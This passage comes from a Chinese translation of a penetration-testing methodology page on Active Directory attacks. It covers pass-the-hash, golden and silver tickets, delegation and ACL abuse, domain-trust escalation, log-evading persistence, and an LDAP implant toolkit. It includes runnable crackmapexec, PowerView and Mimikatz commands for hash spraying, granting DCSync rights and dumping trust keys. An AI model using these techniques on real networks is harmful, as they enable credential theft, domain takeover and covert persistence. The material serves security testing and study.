../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 打印噩梦

此漏洞允许任何经过身份验证的用户**攻陷域控制器**。


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="使用特权凭据会话对-active-directory-进行权限提升"></span><span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>使用特权凭据/会话进行 Active Directory 权限提升

**对于以下技术，普通域用户权限并不足够；你需要一些特殊权限/凭据才能执行这些攻击。**

### <span class="translation-source-anchor" id="提取哈希"></span><span class="translation-source-anchor" id="hash-extraction"></span>哈希提取

希望你已经通过 **攻陷某个本地管理员** 账户，利用了 [AsRepRoast](asreproast.md)、[密码喷洒](password-spraying.md)、[Kerberoast](kerberoast.md)、[Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)（包括中继）、[EvilSSDP](../../generic-methodologies-and-resources/pentesting-network/spoofing-ssdp-and-upnp-devices.md)、[本地提权](../windows-local-privilege-escalation/index.html)。\
接下来， 是时候转储内存和本地存储中的所有哈希了。\
[**阅读此页面，了解获取哈希的不同方法。**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>传递哈希

**获得用户的哈希后**，你可以用它来**冒充**该用户。\
你需要使用某种**工具**来**执行**以**该哈希**进行**NTLM 身份验证**， **或者**你也可以创建一个新的 **sessionlogon**，并将该**哈希** **注入**到 **LSASS** 中，这样每当执行任何 **NTLM 身份验证**时， 就会使用该**哈希**。mimikatz 使用的就是最后一种方法。\
[**阅读此页面了解更多信息。**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>关于哈希传递/密钥传递

此攻击旨在**使用用户的 NTLM 哈希请求 Kerberos 票据**，以此作为常见的、通过 NTLM 协议进行的传递哈希攻击的替代方案。因此，在禁用 NTLM 协议、**只允许使用 Kerberos** 作为身份验证协议的网络中，此方法可能特别**有用**。


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>传递票据

在**传递票据（PTT）** 攻击中，攻击者会**窃取用户的身份验证票据**，而不是用户的密码或哈希值。随后，攻击者利用窃取的票据**冒充该用户**，未经授权访问网络中的资源和服务。


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>凭据复用

如果你拥有某个**本地管理员**的**哈希**或**密码**，应该尝试使用它在其他**电脑**上**本地登录**。

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> 请注意，这种做法会产生大量**痕迹**，而 **LAPS** 可以**缓解**这一问题。

### <span class="translation-source-anchor" id="mssql-滥用与受信任链接"></span><span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>滥用 MSSQL 与受信任链接

如果用户有权限**访问 MSSQL 实例**，就可能利用它在 MSSQL 主机上**执行命令**（前提是以 SA 身份运行）、**窃取** NetNTLM **哈希**，甚至发动**中继** **攻击**。\
如果某个 MSSQL 实例通过数据库链接受到另一个实例的信任， 拥有该链接数据库权限的用户可能能够**利用这种信任关系，在另一个实例上执行查询**。这些信任关系可以串联起来，最终可能到达一个配置不当、允许用户执行命令的数据库。\
**数据库之间的链接即使跨越林信任也仍然有效。**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-资产部署平台滥用"></span><span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>滥用 IT 资产/部署平台

第三方资产盘点和部署套件往往会提供能够获取凭据和执行代码的强大途径。请参阅：

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>不受约束的委派

如果发现某个计算机对象具有属性 [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>)，并且你在该计算机上拥有域权限， 你就能够从内存中导出所有登录该计算机的用户的 TGT。\
因此，如果有一名**域管理员登录该计算机**， 你就能导出他的 TGT，并使用 [票据传递](pass-the-ticket.md)冒充他。\
借助受约束委派，你甚至可以**自动攻陷打印服务器**（希望它是域控制器）。


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>受约束委派

如果某个用户或计算机获准使用“受约束委派”，就能够**冒充任意用户来访问计算机上的某些服务**。\
因此，如果你**攻陷了**该用户/计算机的哈希，就能**冒充任意用户**（甚至是域管理员）来访问某些服务。


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>基于资源的约束委派

在远程计算机的 Active Directory 对象上拥有 **WRITE** 权限，可通过以下方式获得具有**提升权限**的代码执行能力：


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="权限acl-滥用"></span><span class="translation-source-anchor" id="permissionsacls-abuse"></span>滥用权限/ACL

被攻陷的用户可能对某些域对象拥有**有用的权限**，这可能使你能够横向**移动**并**提升**权限。


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-服务滥用"></span><span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>滥用打印后台处理程序服务

发现域内有**后台处理程序服务正在侦听**，就可以加以**滥用**，以**获取新凭据**并**提升权限**。


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="第三方会话滥用"></span><span class="translation-source-anchor" id="third-party-sessions-abuse"></span>滥用第三方会话

如果**其他用户** **访问**这台**已被攻陷的**计算机，就有可能**从内存中获取凭据**，甚至**向他们的进程注入信标**来冒充他们。\
通常，用户会通过 RDP 访问系统， 下面介绍如何对第三方 RDP 会话执行几种攻击：


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS**提供了一套管理已加入域的计算机上**本地管理员密码**的机制，确保密码**随机生成**、各不相同且经常**更改**。这些密码存储在 Active Directory 中，并通过 ACL 控制访问，仅授权用户可以访问。只要有足够的权限访问这些密码，就可以横向转移到其他计算机。


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>证书窃取

有关 AD CS 注册、证书映射和枚举的内容，以及如何开展证书窃取或模板滥用，请参阅[AD 证书概览](ad-certificates.md)。

从被攻陷的计算机**收集证书**可能是提升环境内权限的一种途径：


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="证书模板滥用"></span><span class="translation-source-anchor" id="certificate-templates-abuse"></span>滥用证书模板

如果配置了**存在漏洞的模板**，就可以利用它们来提升权限：


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="使用高权限账户进行-post-exploitation"></span><span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>高权限账户的后渗透

### <span class="translation-source-anchor" id="dump-domain-credentials"></span><span class="translation-source-anchor" id="dumping-domain-credentials"></span>转储域凭据

获得 **域管理员** 甚至更好的 **企业管理员** 权限后，即可**转储** **域数据库**：_ntds.dit_。

[**有关 DCSync 攻击的更多信息，请点击此处**](dcsync.md)。

[**有关如何窃取 NTDS.dit 的更多信息，请点击此处**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

包含 `ntds.dit` 和 `SYSTEM` hive 的可读取备份档案，即使尚未解压，也应视为已暴露的目录材料。密码哈希已过期，并不意味着其他对象属性就是安全的：`description` 等字段中可能包含凭据或操作说明。先检查档案成员名称，并避免将解压后的数据库内容输出到常规枚举结果中。

### <span class="translation-source-anchor" id="将-privesc-用作-persistence"></span><span class="translation-source-anchor" id="privesc-as-persistence"></span>将提权用于持久化

前面讨论的某些技术可以用于持久化。\
例如，你可以：

- 使用户容易受到[**Kerberoast**](kerberoast.md)攻击

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- 使用户容易受到[**ASREPRoast**](asreproast.md)攻击

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- 向用户授予[**DCSync**](#dcsync)权限

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>银票据

**银票据攻击**利用 **NTLM 哈希**（例如**计算机账户的哈希**）为特定服务创建**合法的服务票据 (TGS)**。此方法用于**访问服务权限**。


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>黄金票据

**黄金票据攻击**是指攻击者在 Active Directory (AD) 环境中获取 **krbtgt 账户的 NTLM 哈希**。该账户较为特殊，因为它用于签署所有**票据授予票据 (TGT)**，而这些票据对于在 AD 网络中进行身份验证至关重要。

获得此哈希后，攻击者可以为任意选定账户创建 **TGT**（银票据攻击）。


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>钻石票据

这类票据类似黄金票据，但其伪造方式能够**绕过常见的黄金票据检测机制。**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**账户证书持久化**

**拥有账户证书或能够申请证书**，是持续保留对用户账户访问权限的一种非常有效的方法（即使用户更改密码也不受影响）：


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**域证书持久化**

**也可以使用证书在域内以高权限维持访问：**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder 组

Active Directory 中的 **AdminSDHolder** 对象通过对这些组应用标准的 **访问控制列表（ACL）**，确保 **特权组**（如 Domain Admins 和 Enterprise Admins）的安全，防止未经授权的更改。但是，这项功能也可能被利用；如果攻击者修改 AdminSDHolder 的 ACL，授予普通用户完全访问权限，该用户就能广泛控制所有特权组。因此，这项旨在提供保护的安全措施也可能适得其反，若不加以密切监控，就会导致未经授权的访问。

[**点击此处了解有关 AdminDSHolder 组的更多信息。**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>DSRM 凭据

每个**域控制器（DC）** 中都存在一个**本地管理员**帐户。在此类计算机上获得管理员权限后，可以使用 **mimikatz** 提取本地 Administrator 的哈希值。之后，需要修改注册表以**启用此密码**，从而远程访问本地 Administrator 帐户。


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>ACL 持久化

你可以将一些**特殊权限** **授予**某个**用户**，使该用户日后能够**提升权限**，以访问某些特定域对象。


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>安全描述符

**安全描述符**用于**存储**一个**对象**拥有的、**针对**另一个**对象**的**权限**。如果你只需对对象的**安全描述符** **做出** **一点小改动**，就能获得对该对象非常有用的权限，而无需成为特权组的成员。


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>动态对象反取证 / 规避

滥用 `dynamicObject` 辅助类，创建存续时间很短的主体/GPO/DNS 记录，并设置 `entryTTL`/`msDS-Entry-Time-To-Die`；它们会自行删除且不留下墓碑对象，从而抹除 LDAP 证据，但会留下孤立的 SID、损坏的 `gPLink` 引用，或缓存的 DNS 响应（例如 AdminSDHolder ACE 污染，或恶意的 `gPCFileSysPath`/Active Directory 集成 DNS 重定向）。

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### Skeleton Key

在内存中修改 **LSASS**，设置一个**通用密码**，从而获得对所有域帐户的访问权限。


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>自定义 SSP

[点击此处了解什么是 SSP（安全支持提供程序）。](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
你可以创建**自己的 SSP**，以便以**明文**捕获 以**明文**捕获用于访问计算机的**凭据**。


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

它会在 AD 中注册一个**新的域控制器**，并利用它在指定对象上**推送属性**（SIDHistory、SPN 等），**而不**留下任何与**修改**有关的**日志**。你**需要 DA**权限，并且必须位于**根域**中。\
请注意，如果使用错误的数据，将会留下相当难看的日志。


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>LAPS 持久化

此前我们讨论过，如果你有**足够的权限读取 LAPS 密码**，该如何提升权限。不过，这些密码也可以用于**维持持久性**。\
请查看：


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>森林权限提升 - 域信任

Microsoft 将**森林**视为安全边界。这意味着，**攻陷单个域可能会导致整个森林都被攻陷**。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>基本信息

[**域信任**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>)是一种安全机制，允许来自一个**域**的用户访问另一个**域**中的资源。它本质上是在两个域的身份验证系统之间建立联系，从而使身份验证信息能够顺畅地传递。域建立信任时，会在各自的**域控制器 (DC)** 中交换并保留特定的**密钥**，这些密钥对维护信任关系的完整性至关重要。

通常，如果用户要访问**受信任域**中的服务，必须先向自己域的 DC 请求一种称为**跨领域 TGT**的特殊票证。此 TGT 使用两个域共同约定的共享**密钥**进行加密。然后，用户将此 TGT 提交给**受信任域的 DC**，以获取服务票证（**TGS**）。受信任域的 DC 成功验证跨领域 TGT 后，会签发 TGS，授予用户访问该服务的权限。

**步骤**：

1. **域 1**中的**客户端计算机**使用其**NTLM 哈希**向其**域控制器 (DC1)** 请求**票证授予票证 (TGT)**，以此启动流程。
2. 如果客户端通过身份验证，DC1 就会签发新的 TGT。
3. 随后，客户端向 DC1 请求**跨领域 TGT**，以访问**域 2**中的资源。
4. 作为双向域信任的一部分，跨领域 TGT 使用 DC1 与 DC2 之间共享的**信任密钥**进行加密。
5. 客户端将跨领域 TGT 提交给**域 2 的域控制器 (DC2)**。
6. DC2 使用双方共享的信任密钥验证跨领域 TGT；如果有效，就会为客户端希望访问的域 2 中的服务器签发**票证授予服务票证 (TGS)**。
7. 最后，客户端将此 TGS 提交给服务器。该票证使用服务器的帐户哈希加密，客户端借此获得对域 2 中服务的访问权限。

### <span class="translation-source-anchor" id="different-trusts"></span>不同的信任关系

需要注意的是，**信任关系可以是单向的，也可以是双向的**。在 2 种方式的选项中，两个域会相互信任；但在 **单向**信任关系中，其中一个域是**受信任**域，另一个是**信任**域。在后一种情况下，**你只能从受信任域访问信任域中的资源**。

如果域 A 信任域 B，那么 A 是信任域，B 是受信任域。此外，在**域 A**中，这属于**出站信任**；而在**域 B**中，这属于**入站信任**。

**不同的信任关系**

- **父子信任**：这是同一林中的常见设置，子域会自动与其父域建立双向可传递信任。实际上，这意味着身份验证请求可以在父域和子域之间顺畅传递。
- **跨链接信任**：也称为“快捷信任”，这种信任关系建立在子域之间，用于加快信任引用过程。在复杂的林中，身份验证引用通常必须先向上到达林根域，然后再向下传递到目标域。建立跨链接可以缩短这一过程，在地理位置分散的环境中尤其有益。
- **外部信任**：这种信任关系建立在彼此无关的不同域之间，且本质上不可传递。根据[Microsoft 文档](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>)，外部信任适用于访问当前林之外、且未通过林信任连接的域中的资源。外部信任通过 SID 筛选增强安全性。
- **树根信任**：林根域与新添加的树根之间会自动建立这种信任关系。虽然并不常见，但树根信任对于向林中添加新的域树很重要，它可以让这些域树保留唯一的域名，并确保双向可传递性。更多信息请参阅[Microsoft 指南](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>)。
- **林信任**：这种信任是两个林根域之间的双向可传递信任，同时也会实施 SID 筛选以增强安全性。
- **MIT 信任**：这种信任与非 Windows 的、符合[RFC4120](https://tools.ietf.org/html/rfc4120)的 Kerberos 域建立。MIT 信任较为特殊，适用于需要与 Windows 生态系统之外的 Kerberos 系统集成的环境。

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>**信任关系**的其他区别

- 信任关系可以是**可传递的**（A 信任 B，B 信任 C，那么 A 信任 C），也可以是**不可传递的**。
- 信任关系可以设为**双向信任**（双方互相信任），也可以设为**单向信任**（其中一方只信任另一方）。

### <span class="translation-source-anchor" id="attack-path"></span>攻击路径

1. **枚举**信任关系
2. 检查是否有任何**安全主体**（用户/组/计算机）对**其他域**的资源拥有**访问权限**，例如通过 ACE 条目，或因为属于其他域中的组。查找**跨域关系**（信任关系很可能就是为此而创建的）。
   1. 在这种情况下，Kerberoast 也可能是另一种选择。
3. **攻陷**能够在域之间**横向移动**的**账户**。

攻击者可以通过三种主要机制访问其他域中的资源：

- **本地组成员身份**：主体可能被添加到计算机上的本地组中，例如服务器上的“Administrators”组，从而获得对该计算机的显著控制权。
- **外部域组成员身份**：主体也可以成为外部域中组的成员。不过，这种方法是否有效取决于信任关系的类型和组的范围。
- **访问控制列表 (ACL)**：主体可能会被指定在 **ACL** 中，尤其是作为 **DACL** 中 **ACE** 的实体，从而获得对特定资源的访问权限。如果想深入了解 ACL、DACL 和 ACE 的运作机制，题为“[袖中藏着一条 ACE](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)”的白皮书是极有价值的参考资料。<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>查找拥有权限的外部用户/组

你可以检查 **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`**，以查找域中的外部安全主体。这些用户/组来自**外部域/林**。

你可以在 **BloodHound** 中检查，或使用 powerview：

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>从子域到父域的林权限提升

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

枚举域信任关系的其他方法：

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> 有**两个受信任密钥**，一个用于 _子域 --> 父域_，另一个用于 _父域_ --> _子域_。\
> 可以使用以下命令查看当前域使用的密钥：
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>注入 SID-History

利用 SID-History 注入滥用信任关系，以企业管理员身份提升权限至子域/父域：


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="利用可写的-configuration-nc"></span><span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>利用可写的配置命名上下文

了解如何利用配置命名上下文 (NC) 至关重要。在 Active Directory (AD) 环境中，配置 NC 是整个林的配置数据中央存储库。这些数据会复制到林中的每个域控制器 (DC)，其中可写 DC 会保留一份可写的配置 NC 副本。要利用这一点，必须在 DC 上拥有 **SYSTEM 权限**，最好是在子域 DC 上。

**将 GPO 链接到根 DC 站点**

配置 NC 的 Sites 容器包含 AD 林中所有已加入域的计算机所在站点的信息。攻击者只要在任意 DC 上拥有 SYSTEM 权限，就可以将 GPO 链接到根 DC 站点。此举可能通过操纵应用于这些站点的策略来危及根域的安全。

如需深入了解，可查阅关于[绕过 SID 筛选](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)的研究。<sup>[[12]](#references)</sup>

**攻陷林中的任意 gMSA**

一种攻击途径是针对域内具有特权的 gMSA。计算 gMSA 密码所必需的 KDS 根密钥存储在配置 NC 中。只要在任意 DC 上拥有 SYSTEM 权限，就可以访问 KDS 根密钥，并计算整个林中任意 gMSA 的密码。

详细分析和分步指南请参阅：


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

互补的委派 MSA 攻击（BadSuccessor——滥用迁移属性）：


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

其他外部研究：[Golden gMSA Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)。<sup>[[13]](#references)</sup>

**架构更改攻击**

此方法需要耐心等待新的特权 AD 对象创建。攻击者拥有 SYSTEM 权限后，可以修改 AD 架构，授予任意用户对所有类的完全控制权。这可能导致未经授权地访问和控制新创建的 AD 对象。

更多内容请参阅[架构更改信任攻击](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)。<sup>[[14]](#references)</sup>

**借助 ADCS ESC5 从 DA 晋升为 EA**

ADCS ESC5 漏洞针对公钥基础设施 (PKI) 对象的控制权，利用该漏洞可创建证书模板，从而实现以林内任意用户身份进行身份验证。由于 PKI 对象位于 Configuration NC 中，攻陷一个可写子域控制器即可实施 ESC5 攻击。

更多详情请参阅[借助 ESC5 从 DA 晋升为 EA](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)。<sup>[[15]](#references)</sup>在没有 ADCS 的情况下，攻击者也能够设置所需组件， 相关讨论请参阅[将子域管理员权限提升为企业管理员权限](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)。<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="外部林域---单向入站或双向"></span><span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>外部林域——单向（入站）或双向

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

在此情形下，**外部域信任你的域**，因此你对其拥有**未知权限**。你需要找出**你所在域的哪些主体对外部域拥有哪些访问权限**，然后尝试利用这些权限：


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="外部林域---单向出站"></span><span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>外部林域——单向（出站）

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

在此情形下，**你的域**正在将某些**权限**授予来自**其他域**的主体，并对其表示**信任**。

但是，当某个**域受到信任**时，信任方域会**创建一个用户**，其用户名**可预测**，并将**受信任域的密码用作密码**。这意味着可以**访问信任方域中的用户，以进入受信任域**进行枚举，并尝试进一步提升权限：


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

另一种攻陷受信任域的方法，是找到一个[**SQL 受信任链接**](abusing-ad-mssql.md#mssql-trusted-links)，它的创建方向与**域信任方向相反**（这种情况并不常见）。

另一种攻陷受信任域的方法，是在一台**受信任域用户可以访问**的计算机上等待该用户通过**RDP**登录。随后，攻击者可以向 RDP 会话进程注入代码，并从中**访问受害者的源域**。\
此外，如果**受害者挂载了自己的硬盘**， 攻击者就可以从**RDP 会话**进程将**后门**写入该硬盘的**启动文件夹**。此技术称为**RDPInception。**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="域信任滥用缓解措施"></span><span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>域信任滥用的缓解措施

### <span class="translation-source-anchor" id="sid-filtering"></span>**SID 筛选：**

- SID 筛选可缓解利用 SID 历史记录属性跨林信任发起的攻击；默认情况下，所有林间信任均已启用 SID 筛选。这基于一种假设：林内信任是安全的。按照 Microsoft 的立场，安全边界是林，而不是域。
- 不过，这有个问题：SID 筛选可能会干扰应用程序和用户访问，因此有时会被停用。

### <span class="translation-source-anchor" id="selective-authentication"></span>**选择性身份验证：**

- 对于林间信任，启用选择性身份验证可确保来自两个林的用户不会自动通过身份验证。相反，用户必须获得明确授权，才能访问信任域或林中的域和服务器。
- 需要注意的是，这些措施无法防范对可写配置命名上下文 (NC) 的利用，也无法防范针对信任帐户的攻击。

[**更多关于 ired.team 中域信任的信息。**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="基于-ldap-的-ad-主机内植入体滥用"></span><span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>基于 LDAP 的 AD 滥用：从主机内植入体发起

[LDAP BOF Collection](https://github.com/P0142/LDAP-Bof-Collection) 将 bloodyAD 风格的 LDAP 基元重新实现为 x64 Beacon 对象文件，可完全在主机内植入体（例如 Adaptix C2）中运行。操作人员使用 `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make` 编译该工具包，加载 `ldap.axs`，然后从 beacon 调用 `ldap <subcommand>`。所有流量都通过当前登录安全上下文经由 LDAP (389)（使用签名/密封）或 LDAPS (636)（自动信任证书）传输，因此无需 SOCKS 代理或磁盘痕迹。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="植入体端-ldap-枚举"></span><span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>植入体侧的 LDAP 枚举

- `get-users`、`get-computers`、`get-groups`、`get-usergroups` 和 `get-groupmembers` 会将短名称/OU 路径解析为完整 DN，并转储相应对象。
- `get-object`、`get-attribute` 和 `get-domaininfo` 会提取任意属性（包括安全描述符），以及从 `rootDSE` 获取林/域元数据。
- `get-uac`、`get-spn`、`get-delegation` 和 `get-rbcd` 可直接从 LDAP 中提取可供烘焙攻击的目标、委派设置，以及现有的[基于资源的约束委派](resource-based-constrained-delegation.md)描述符。
- `get-acl` 和 `get-writable --detailed` 会解析 DACL，列出受托主体、权限（GenericAll/WriteDACL/WriteOwner/属性写入）及继承关系，从而立即确定可用于 ACL 权限提升的目标。

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="用于提权与持久化的-ldap-写入原语"></span><span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>用于权限提升和持久化的 LDAP 写入基元

- 对象创建 BOF（`add-user`、`add-computer`、`add-group`、`add-ou`）可让操作人员在具有 OU 权限的任意位置创建新的主体或计算机帐户。找到写入属性的权限后，`add-groupmember`、`set-password`、`add-attribute` 和 `set-attribute` 可直接劫持目标。
- 面向 ACL 的命令，例如 `add-ace`、`set-owner`、`add-genericall`、`add-genericwrite` 和 `add-dcsync`，可将对任意 AD 对象的 WriteDACL/WriteOwner 权限转化为重置密码、控制组成员身份、或获得 DCSync 复制权限，而不会留下 PowerShell/ADSI 痕迹。`remove-*` 对应命令可清理注入的 ACE。

### <span class="translation-source-anchor" id="委派roasting-与-kerberos-滥用"></span><span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>委派、烘焙攻击和 Kerberos 滥用

- `add-spn`/`set-spn` 可立即使被攻陷的用户成为 Kerberoast 攻击目标；`add-asreproastable`（切换 UAC 标志）可将其标记为 AS-REP 烘焙攻击目标，而无需触碰密码。
- 委派宏（`add-delegation`、`set-delegation`、`add-constrained`、`add-unconstrained`、`add-rbcd`）可从 beacon 修改 `msDS-AllowedToDelegateTo`、UAC 标志或 `msDS-AllowedToActOnBehalfOfOtherIdentity`， 从而启用约束/非约束/RBCD 攻击路径，并免去使用远程 PowerShell 或 RSAT 的需要。

### <span class="translation-source-anchor" id="sidhistory-注入ou-迁移与攻击面塑造"></span><span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>SID 历史注入、OU 迁移与攻击面塑造

- `add-sidhistory` 可将特权 SID 注入受控主体的 SID 历史记录中（参见 [SID 历史注入](sid-history-injection.md)），通过 LDAP/LDAPS 实现隐蔽的访问权限继承。
- `move-object` 会更改计算机或用户的 DN/OU，使攻击者能先将资产纳入委派权限范围，再使用 `set-password`、`add-groupmember` 或 `add-spn`。有关移动权限和继承检查，请参阅 [OU 迁移与继承权限](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions)。
- 范围严格限定的移除命令（`remove-attribute`、`remove-delegation`、`remove-rbcd`、`remove-uac`、`remove-groupmember` 等）可在操作者获取凭据或建立持久化后迅速回滚，从而最大限度减少遥测痕迹。

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure 与 Azure -> AD


{{#ref}}
